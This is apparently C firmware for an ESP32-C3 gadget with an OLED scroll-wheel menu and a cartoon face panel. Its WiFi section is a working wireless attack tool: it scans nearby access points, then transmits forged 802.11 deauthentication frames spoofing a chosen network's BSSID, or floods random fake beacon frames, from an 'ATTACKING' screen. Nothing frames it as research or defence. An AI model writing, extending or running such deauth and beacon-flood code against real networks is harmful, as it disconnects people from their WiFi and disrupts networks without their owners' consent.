/*
 * Net — ESP32-C3 SuperMini
 * BTN: GPIO0=DOWN  GPIO1=SEL  GPIO2=UP
 * OLED 0.96" I2C  SDA=8 SCL=9
 */

#include <string.h>
#include <stdlib.h>
#include <stdio.h>
#include <math.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "freertos/semphr.h"
#include "esp_wifi.h"
#include "esp_event.h"
#include "esp_log.h"
#include "esp_system.h"
#include "esp_random.h"
#include "nvs_flash.h"
#include "driver/gpio.h"
#include "driver/i2c.h"
#include "esp_private/wifi.h"

/* ═══ PINS ═══ */
#define SDA_PIN     8
#define SCL_PIN     9
#define BTN_DOWN    GPIO_NUM_0
#define BTN_SEL     GPIO_NUM_1
#define BTN_UP      GPIO_NUM_2
#define DEBOUNCE_MS 160

#define MAX_APS     20
#define SSID_LEN    33

/* ═══════════════════════════════════════════
 *  SSD1306 DRIVER
 * ═══════════════════════════════════════════ */
static uint8_t obuf[1024];

static void i2c_send(uint8_t *d, size_t n){
    i2c_cmd_handle_t h=i2c_cmd_link_create();
    i2c_master_start(h);
    i2c_master_write_byte(h,(0x3C<<1)|I2C_MASTER_WRITE,1);
    i2c_master_write(h,d,n,1);
    i2c_master_stop(h);
    i2c_master_cmd_begin(I2C_NUM_0,h,pdMS_TO_TICKS(100));
    i2c_cmd_link_delete(h);
}
static void ocmd(uint8_t c){uint8_t b[2]={0x00,c};i2c_send(b,2);}

static void oled_init(void){
    i2c_config_t cfg={
        .mode=I2C_MODE_MASTER,.sda_io_num=SDA_PIN,.scl_io_num=SCL_PIN,
        .sda_pullup_en=GPIO_PULLUP_ENABLE,.scl_pullup_en=GPIO_PULLUP_ENABLE,
        .master.clk_speed=400000,
    };
    i2c_param_config(I2C_NUM_0,&cfg);
    i2c_driver_install(I2C_NUM_0,I2C_MODE_MASTER,0,0,0);
    vTaskDelay(pdMS_TO_TICKS(50));
    uint8_t s[]={0xAE,0xD5,0x80,0xA8,0x3F,0xD3,0x00,0x40,
                 0x8D,0x14,0x20,0x00,0xA1,0xC8,0xDA,0x12,
                 0x81,0xCF,0xD9,0xF1,0xDB,0x40,0xA4,0xA6,0xAF};
    for(int i=0;i<(int)sizeof(s);i++) ocmd(s[i]);
    memset(obuf,0,sizeof(obuf));
}
static void oled_flush(void){
    ocmd(0x21);ocmd(0);ocmd(127);
    ocmd(0x22);ocmd(0);ocmd(7);
    uint8_t p[17];p[0]=0x40;
    for(int i=0;i<1024;i+=16){memcpy(p+1,obuf+i,16);i2c_send(p,17);}
}
static void oled_clear(void){memset(obuf,0,1024);}
static void opx(int x,int y,uint8_t v){
    if(x<0||x>127||y<0||y>63)return;
    if(v) obuf[(y/8)*128+x]|=(1<<(y%8));
    else  obuf[(y/8)*128+x]&=~(1<<(y%8));
}
static void ohline(int y){for(int i=0;i<128;i++)opx(i,y,1);}
static void orect(int x,int y,int w,int h){
    for(int i=x;i<x+w;i++)for(int j=y;j<y+h;j++)opx(i,j,1);
}

/* ═══ 5x7 font ═══ */
static const uint8_t F5[][5]={
{0,0,0,0,0},{0,0,95,0,0},{0,7,0,7,0},{20,127,20,127,20},
{36,42,127,42,18},{35,19,8,100,98},{54,73,85,34,80},{0,5,3,0,0},
{0,28,34,65,0},{0,65,34,28,0},{8,42,28,42,8},{8,8,62,8,8},
{0,80,48,0,0},{8,8,8,8,8},{0,96,96,0,0},{32,16,8,4,2},
{62,81,73,69,62},{0,66,127,64,0},{66,97,81,73,70},{33,65,69,75,49},
{24,20,18,127,16},{39,69,69,69,57},{60,74,73,73,48},{1,113,9,5,3},
{54,73,73,73,54},{6,73,73,41,30},{0,54,54,0,0},{0,86,54,0,0},
{0,8,20,34,65},{20,20,20,20,20},{65,34,20,8,0},{2,1,81,9,6},
{50,73,121,65,62},{126,17,17,17,126},{127,73,73,73,54},{62,65,65,65,34},
{127,65,65,34,28},{127,73,73,73,65},{127,9,9,9,1},{62,65,73,73,122},
{127,8,8,8,127},{0,65,127,65,0},{32,64,65,63,1},{127,8,20,34,65},
{127,64,64,64,64},{127,2,4,2,127},{127,4,8,16,127},{62,65,65,65,62},
{127,9,9,9,6},{62,65,81,33,94},{127,9,25,41,70},{70,73,73,73,49},
{1,1,127,1,1},{63,64,64,64,63},{31,32,64,32,31},{63,64,56,64,63},
{99,20,8,20,99},{7,8,112,8,7},{97,81,73,69,67},{0,127,65,65,0},
{2,4,8,16,32},{0,65,65,127,0},{4,2,1,2,4},{64,64,64,64,64},
{0,1,2,4,0},{32,84,84,84,120},{127,72,68,68,56},{56,68,68,68,32},
{56,68,68,72,127},{56,84,84,84,24},{8,126,9,1,2},{8,20,84,84,60},
{127,8,4,4,120},{0,68,125,64,0},{32,64,68,61,0},{0,127,16,40,68},
{0,65,127,64,0},{124,4,24,4,120},{124,8,4,4,120},{56,68,68,68,56},
{124,20,20,20,8},{8,20,20,24,124},{124,8,4,4,8},{72,84,84,84,32},
{4,63,68,64,32},{60,64,64,32,124},{28,32,64,32,28},{60,64,48,64,60},
{68,40,16,40,68},{12,80,80,80,60},{68,100,84,76,68},
};

/* draw char at scale (1=5x7, 2=10x14) */
static void ochar_s(int x,int y,char c,int s){
    if(c<0x20||c>'z')return;
    const uint8_t *g=F5[c-0x20];
    for(int col=0;col<5;col++)
        for(int row=0;row<7;row++)
            if((g[col]>>row)&1)
                for(int sx=0;sx<s;sx++)
                    for(int sy=0;sy<s;sy++)
                        opx(x+col*s+sx,y+row*s+sy,1);
}
static void ostr_s(int x,int y,const char *str,int s){
    while(*str){ochar_s(x,y,*str++,s);x+=(5*s+s);}
}
/* inverted string */
static void ostr_inv(int x,int y,const char *str,int s){
    int w=0;const char*p=str;while(*p++){w+=(5*s+s);}
    orect(x-2,y-1,w+2,7*s+2);
    while(*str){
        const uint8_t *g=F5[*str-0x20];
        for(int col=0;col<5;col++)
            for(int row=0;row<7;row++)
                if((g[col]>>row)&1)
                    for(int sx=0;sx<s;sx++)
                        for(int sy=0;sy<s;sy++)
                            opx(x+col*s+sx,y+row*s+sy,0);
        x+=(5*s+s);str++;
    }
}

/* ═══════════════════════════════════════════
 *  ASCII FACE  — right side panel
 *  Drawn as actual pixel art, 24px wide
 *  Face: (^.^)♡  angry: (>.<)
 * ═══════════════════════════════════════════ */
static void draw_face_panel(bool angry){
    int px=104; /* left edge of face panel */
    /* vertical divider */
    for(int y=0;y<64;y++) opx(px-2,y,1);

    int cx=px+10, cy=32;

    /* head oval */
    for(int dx=-9;dx<=9;dx++)
        for(int dy=-11;dy<=11;dy++)
            if(dx*dx*121+dy*dy*81<=9*9*121) opx(cx+dx,cy+dy,1);
    for(int dx=-7;dx<=7;dx++)
        for(int dy=-9;dy<=9;dy++)
            if(dx*dx*121+dy*dy*81<=7*7*117) opx(cx+dx,cy+dy,0);

    /* ears */
    opx(cx-8,cy-10,1);opx(cx-9,cy-11,1);opx(cx-7,cy-11,1);
    opx(cx+8,cy-10,1);opx(cx+9,cy-11,1);opx(cx+7,cy-11,1);

    if(!angry){
        /* eyes ^ ^ */
        /* left eye ^ */
        opx(cx-4,cy-3,1);opx(cx-3,cy-4,1);opx(cx-2,cy-3,1);
        /* right eye ^ */
        opx(cx+2,cy-3,1);opx(cx+3,cy-4,1);opx(cx+4,cy-3,1);
        /* dot under eyes */
        opx(cx-3,cy-2,1);opx(cx+3,cy-2,1);
        /* blush */
        opx(cx-7,cy,1);opx(cx-6,cy,1);opx(cx-7,cy+1,1);
        opx(cx+5,cy,1);opx(cx+6,cy,1);opx(cx+6,cy+1,1);
        /* w-smile */
        opx(cx-3,cy+3,1);opx(cx-2,cy+4,1);opx(cx-1,cy+3,1);
        opx(cx,  cy+3,1);opx(cx+1,cy+4,1);opx(cx+2,cy+3,1);
        /* heart top right of face */
        opx(cx+5,cy-7,1);opx(cx+6,cy-8,1);opx(cx+7,cy-7,1);
        opx(cx+6,cy-6,1);opx(cx+4,cy-8,1);opx(cx+8,cy-8,1);
    } else {
        /* eyes > < */
        opx(cx-4,cy-4,1);opx(cx-3,cy-3,1);opx(cx-2,cy-4,1);
        opx(cx+2,cy-4,1);opx(cx+3,cy-3,1);opx(cx+4,cy-4,1);
        /* angry brows */
        opx(cx-4,cy-6,1);opx(cx-3,cy-5,1);opx(cx-2,cy-6,1);
        opx(cx+2,cy-6,1);opx(cx+3,cy-5,1);opx(cx+4,cy-6,1);
        /* sweat drop */
        opx(cx+6,cy-4,1);opx(cx+6,cy-3,1);opx(cx+7,cy-2,1);
        /* frown */
        opx(cx-3,cy+4,1);opx(cx-2,cy+3,1);opx(cx-1,cy+3,1);
        opx(cx,  cy+3,1);opx(cx+1,cy+3,1);opx(cx+2,cy+4,1);
        /* ! */
        opx(cx,cy+6,1);opx(cx,cy+7,1);opx(cx,cy+8,1);opx(cx,cy+10,1);
    }
}

/* ═══════════════════════════════════════════
 *  SCROLL WHEEL ENGINE
 *  Real physics: items slide with momentum,
 *  snap to nearest slot with easing.
 *  scroll_pos is in fixed-point (<<8),
 *  one integer unit = one item height in px.
 * ═══════════════════════════════════════════ */
#define ITEM_H      18   /* px per item */
#define WHEEL_X     0
#define WHEEL_W     100  /* leave 28px for face */
#define WHEEL_CY    32

/* fixed-point position: scroll_pos>>8 = item index at centre */
static int32_t scroll_pos   = 0;   /* <<8 fixed */
static int32_t scroll_vel   = 0;   /* <<8 per frame */
static int     scroll_target= 0;   /* item index to snap to */
static bool    scroll_snap  = true;

static void scroll_press_up(void){
    scroll_target--;
    scroll_snap=true;
}
static void scroll_press_down(void){
    scroll_target++;
    scroll_snap=true;
}
static void scroll_clamp(int count){
    if(scroll_target<0) scroll_target=0;
    if(scroll_target>count-1) scroll_target=count-1;
}
static void scroll_update(void){
    /* spring towards target */
    int32_t target_fp = (int32_t)scroll_target << 8;
    int32_t diff = target_fp - scroll_pos;
    scroll_vel = scroll_vel/2 + diff/4;
    scroll_pos += scroll_vel;
    /* clamp overshoot */
    if(abs(scroll_pos - target_fp)<3 && abs(scroll_vel)<3){
        scroll_pos = target_fp;
        scroll_vel = 0;
    }
}

/* draw the wheel — items rendered relative to fractional scroll_pos */
static void draw_wheel(const char **items,int count,const char *title,bool face){
    /* title */
    ostr_s(2,0,title,1);
    ohline(9);

    /* usable width */
    int w = face ? WHEEL_W : 128;

    /* fractional centre position in items */
    float centre = (float)scroll_pos / 256.0f;

    for(int i=0;i<count;i++){
        /* pixel offset of item i from screen centre */
        float offset = (i - centre) * ITEM_H;
        int y = (int)(WHEEL_CY + offset) - 7; /* text top */
        if(y < 10 || y > 54) continue;

        /* distance from centre for dimming */
        float dist = fabsf(i - centre);
        bool  is_sel = (dist < 0.3f);

        if(is_sel){
            /* highlight bar + inverted text */
            orect(WHEEL_X, y-2, w, 15);
            /* left arrow */
            opx(1,y+4,1);opx(2,y+3,1);opx(2,y+5,1);opx(3,y+4,1);
            /* right arrow */
            opx(w-2,y+4,1);opx(w-3,y+3,1);opx(w-3,y+5,1);opx(w-4,y+4,1);
            ostr_inv(WHEEL_X+8, y, items[i], 1);
        } else if(dist<1.6f){
            /* neighbour — normal, slightly indented */
            ostr_s(WHEEL_X+14, y+1, items[i], 1);
        }
        /* items beyond ±1.6 not drawn = fade out effect */
    }

    /* right-edge scroll bar */
    int bar_h = 44;
    int bar_y = 10;
    opx(w-1,bar_y,1);opx(w-1,bar_y+bar_h,1);
    if(count>1){
        int dot_y = bar_y + (bar_h * scroll_target)/(count-1);
        orect(w-2,dot_y-1,3,3);
    }
}

/* ═══════════════════════════════════════════
 *  WIFI
 * ═══════════════════════════════════════════ */
typedef struct { char ssid[SSID_LEN];uint8_t bssid[6];uint8_t ch;int8_t rssi; } ap_t;
static ap_t  aps[MAX_APS];
static int   ap_count=0;
static SemaphoreHandle_t ap_mtx;

static uint8_t deauth_pkt[26]={
    0xC0,0x00,0x00,0x00,
    0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,
    0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x00,0x07,0x00
};
static uint8_t beacon_pkt[128];
static int     beacon_len=0;

static void build_beacon(const char *ssid,const uint8_t *bssid,uint8_t ch){
    int i=0;
    beacon_pkt[i++]=0x80;beacon_pkt[i++]=0x00;
    beacon_pkt[i++]=0xFF;beacon_pkt[i++]=0xFF;
    for(int j=0;j<6;j++) beacon_pkt[i++]=0xFF;
    for(int j=0;j<6;j++) beacon_pkt[i++]=bssid[j];
    for(int j=0;j<6;j++) beacon_pkt[i++]=bssid[j];
    beacon_pkt[i++]=0;beacon_pkt[i++]=0;
    for(int j=0;j<8;j++) beacon_pkt[i++]=0;
    beacon_pkt[i++]=0x64;beacon_pkt[i++]=0x00;
    beacon_pkt[i++]=0x01;beacon_pkt[i++]=0x04;
    uint8_t sl=(uint8_t)strlen(ssid);
    beacon_pkt[i++]=0x00;beacon_pkt[i++]=sl;
    memcpy(beacon_pkt+i,ssid,sl);i+=sl;
    beacon_pkt[i++]=0x03;beacon_pkt[i++]=0x01;beacon_pkt[i++]=ch;
    beacon_len=i;
}

static bool  atk_active=false;
static int   atk_target=0;
static int   atk_mode=0;

static void attack_task(void *arg){
    while(1){
        if(atk_active){
            xSemaphoreTake(ap_mtx,portMAX_DELAY);
            ap_t *ap=&aps[atk_target];
            esp_wifi_set_channel(ap->ch,WIFI_SECOND_CHAN_NONE);
            if(atk_mode==0){
                memcpy(deauth_pkt+10,ap->bssid,6);
                memcpy(deauth_pkt+16,ap->bssid,6);
                for(int i=0;i<15;i++)
                    esp_wifi_internal_tx(WIFI_IF_STA,deauth_pkt,sizeof(deauth_pkt));
            } else {
                uint8_t fb[6];
                for(int b=0;b<6;b++) fb[b]=esp_random()&0xFF;
                char fs[9];snprintf(fs,sizeof(fs),"%08lX",(unsigned long)esp_random());
                build_beacon(fs,fb,ap->ch);
                for(int i=0;i<25;i++)
                    esp_wifi_internal_tx(WIFI_IF_STA,beacon_pkt,beacon_len);
            }
            xSemaphoreGive(ap_mtx);
        }
        vTaskDelay(pdMS_TO_TICKS(atk_active?5:50));
    }
}

/* ═══════════════════════════════════════════
 *  SCREENS
 * ═══════════════════════════════════════════ */
typedef enum {
    SCR_BOOT,SCR_HOME,SCR_WIFI,SCR_BLE,
    SCR_SCAN,SCR_AP_LIST,SCR_ATK_MODE,SCR_ATTACKING,
} scr_t;
static scr_t scr=SCR_BOOT;

static const char *home_items[]={"WiFi","BLE"};
static const char *wifi_items[]={"Deauth","Beacon","Back"};
static const char *atk_items[] ={"Deauth","Beacon"};

static void do_scan(void){
    wifi_scan_config_t cfg={.ssid=NULL,.bssid=NULL,.channel=0,.show_hidden=true};
    esp_wifi_scan_start(&cfg,true);
    uint16_t n=MAX_APS;
    wifi_ap_record_t rec[MAX_APS];
    esp_wifi_scan_get_ap_records(&n,rec);
    xSemaphoreTake(ap_mtx,portMAX_DELAY);
    ap_count=(int)n;
    for(int i=0;i<ap_count;i++){
        memcpy(aps[i].ssid,rec[i].ssid,SSID_LEN);
        memcpy(aps[i].bssid,rec[i].bssid,6);
        aps[i].ch=rec[i].primary;aps[i].rssi=rec[i].rssi;
    }
    xSemaphoreGive(ap_mtx);
}

/* build AP name list */
static const char *ap_names[MAX_APS];
static char ap_name_bufs[MAX_APS][SSID_LEN];

static void rebuild_ap_names(void){
    for(int i=0;i<ap_count;i++){
        snprintf(ap_name_bufs[i],SSID_LEN,"%.14s",aps[i].ssid);
        ap_names[i]=ap_name_bufs[i];
    }
}

/* ═══════════════════════════════════════════
 *  BUTTONS
 * ═══════════════════════════════════════════ */
static TickType_t last_btn[3]={0};
static bool btn(gpio_num_t pin,int i){
    if(!gpio_get_level(pin)){
        TickType_t n=xTaskGetTickCount();
        if(n-last_btn[i]>pdMS_TO_TICKS(DEBOUNCE_MS)){last_btn[i]=n;return true;}
    }
    return false;
}

/* ═══════════════════════════════════════════
 *  UI TASK
 * ═══════════════════════════════════════════ */
static uint32_t boot_tick=0;

static void ui_task(void *arg){
    boot_tick=xTaskGetTickCount();

    while(1){
        bool up =btn(BTN_UP, 2);
        bool dn =btn(BTN_DOWN,0);
        bool sel=btn(BTN_SEL, 1);
        oled_clear();

        switch(scr){

        /* ── BOOT splash ── */
        case SCR_BOOT:{
            ostr_s(14,4,"net",2);
            draw_face_panel(false);
            ostr_s(2,50,"v1.0",1);
            /* after 2s go home */
            if(xTaskGetTickCount()-boot_tick > pdMS_TO_TICKS(2000)){
                scr=SCR_HOME;
                scroll_target=0;scroll_pos=0;scroll_vel=0;
            }
            break;
        }

        /* ── HOME ── */
        case SCR_HOME:{
            scroll_clamp(2);
            scroll_update();
            draw_wheel(home_items,2,"net",true);
            draw_face_panel(false);
            if(up){scroll_press_up();scroll_clamp(2);}
            if(dn){scroll_press_down();scroll_clamp(2);}
            if(sel){
                int s=scroll_target;
                scroll_target=0;scroll_pos=0;scroll_vel=0;
                if(s==0) scr=SCR_WIFI;
                else     scr=SCR_BLE;
            }
            break;
        }

        /* ── WIFI MENU ── */
        case SCR_WIFI:{
            scroll_clamp(3);
            scroll_update();
            draw_wheel(wifi_items,3,"WiFi",true);
            draw_face_panel(false);
            if(up){scroll_press_up();scroll_clamp(3);}
            if(dn){scroll_press_down();scroll_clamp(3);}
            if(sel){
                int s=scroll_target;
                scroll_target=0;scroll_pos=0;scroll_vel=0;
                if(s==2){scr=SCR_HOME;}
                else{
                    atk_mode=s;
                    scr=SCR_SCAN;
                }
            }
            break;
        }

        /* ── BLE (stub) ── */
        case SCR_BLE:{
            ostr_s(2,0,"BLE",1);ohline(9);
            ostr_s(4,20,"coming",1);
            ostr_s(4,32,"soon~",1);
            draw_face_panel(false);
            if(sel||dn){
                scroll_target=0;scroll_pos=0;scroll_vel=0;
                scr=SCR_HOME;
            }
            break;
        }

        /* ── SCAN ── */
        case SCR_SCAN:{
            ostr_s(4,10,"Scanning",1);
            /* spinning dot animation */
            static int spin=0; spin=(spin+1)%4;
            const char *dots[4]={".",". ",".. ","..."};
            ostr_s(4,22,dots[spin],1);
            draw_face_panel(false);
            oled_flush();
            do_scan();
            rebuild_ap_names();
            scroll_target=0;scroll_pos=0;scroll_vel=0;
            scr=(ap_count>0)?SCR_AP_LIST:SCR_WIFI;
            break;
        }

        /* ── AP LIST ── */
        case SCR_AP_LIST:{
            if(ap_count==0){
                ostr_s(4,20,"No APs",1);
                draw_face_panel(false);
                if(sel){scroll_target=0;scroll_pos=0;scr=SCR_WIFI;}
            } else {
                scroll_clamp(ap_count);
                scroll_update();
                draw_wheel(ap_names,ap_count,"APs",true);
                /* show rssi + ch of selected */
                char info[16];
                snprintf(info,sizeof(info),"ch%d %ddBm",
                    aps[scroll_target].ch,aps[scroll_target].rssi);
                ostr_s(2,56,info,1);
                draw_face_panel(false);
                if(up){scroll_press_up();scroll_clamp(ap_count);}
                if(dn){scroll_press_down();scroll_clamp(ap_count);}
                if(sel){
                    atk_target=scroll_target;
                    scroll_target=atk_mode;
                    scroll_pos=(int32_t)scroll_target<<8;
                    scroll_vel=0;
                    scr=SCR_ATK_MODE;
                }
            }
            break;
        }

        /* ── ATTACK MODE SELECT ── */
        case SCR_ATK_MODE:{
            scroll_clamp(2);
            scroll_update();
            draw_wheel(atk_items,2,"Mode",true);
            draw_face_panel(false);
            if(up){scroll_press_up();scroll_clamp(2);}
            if(dn){scroll_press_down();scroll_clamp(2);}
            if(sel){
                atk_mode=scroll_target;
                atk_active=false;
                scroll_target=0;scroll_pos=0;scroll_vel=0;
                scr=SCR_ATTACKING;
            }
            break;
        }

        /* ── ATTACKING ── */
        case SCR_ATTACKING:{
            char buf[20];
            ostr_s(0,0,atk_mode==0?"DEAUTH":"BEACON",1);
            ohline(9);
            snprintf(buf,sizeof(buf),"%.13s",aps[atk_target].ssid);
            ostr_s(0,12,buf,1);
            snprintf(buf,sizeof(buf),"ch%d",aps[atk_target].ch);
            ostr_s(0,22,buf,1);
            ostr_s(0,34,atk_active?"RUNNING":"STOPPED",1);
            ostr_s(0,52,"SEL=tog UP=back",1);
            draw_face_panel(atk_active);
            if(sel) atk_active=!atk_active;
            if(up){
                atk_active=false;
                scroll_target=atk_target;
                scroll_pos=(int32_t)scroll_target<<8;
                scroll_vel=0;
                scr=SCR_AP_LIST;
            }
            break;
        }

        }/* switch */

        oled_flush();
        vTaskDelay(pdMS_TO_TICKS(33)); /* ~30fps */
    }
}

/* ═══════════════════════════════════════════
 *  APP MAIN
 * ═══════════════════════════════════════════ */
void app_main(void){
    nvs_flash_init();
    gpio_config_t io={
        .pin_bit_mask=(1ULL<<BTN_UP)|(1ULL<<BTN_DOWN)|(1ULL<<BTN_SEL),
        .mode=GPIO_MODE_INPUT,.pull_up_en=GPIO_PULLUP_ENABLE,
        .pull_down_en=GPIO_PULLDOWN_DISABLE,.intr_type=GPIO_INTR_DISABLE,
    };
    gpio_config(&io);
    oled_init();
    oled_clear();oled_flush();

    esp_netif_init();
    esp_event_loop_create_default();
    esp_netif_create_default_wifi_sta();
    wifi_init_config_t wc=WIFI_INIT_CONFIG_DEFAULT();
    esp_wifi_init(&wc);
    esp_wifi_set_storage(WIFI_STORAGE_RAM);
    esp_wifi_set_mode(WIFI_MODE_STA);
    esp_wifi_start();
    esp_wifi_set_promiscuous(true);

    ap_mtx=xSemaphoreCreateMutex();
    xTaskCreate(attack_task,"atk",4096,NULL,5,NULL);
    xTaskCreate(ui_task,    "ui", 8192,NULL,4,NULL);
}
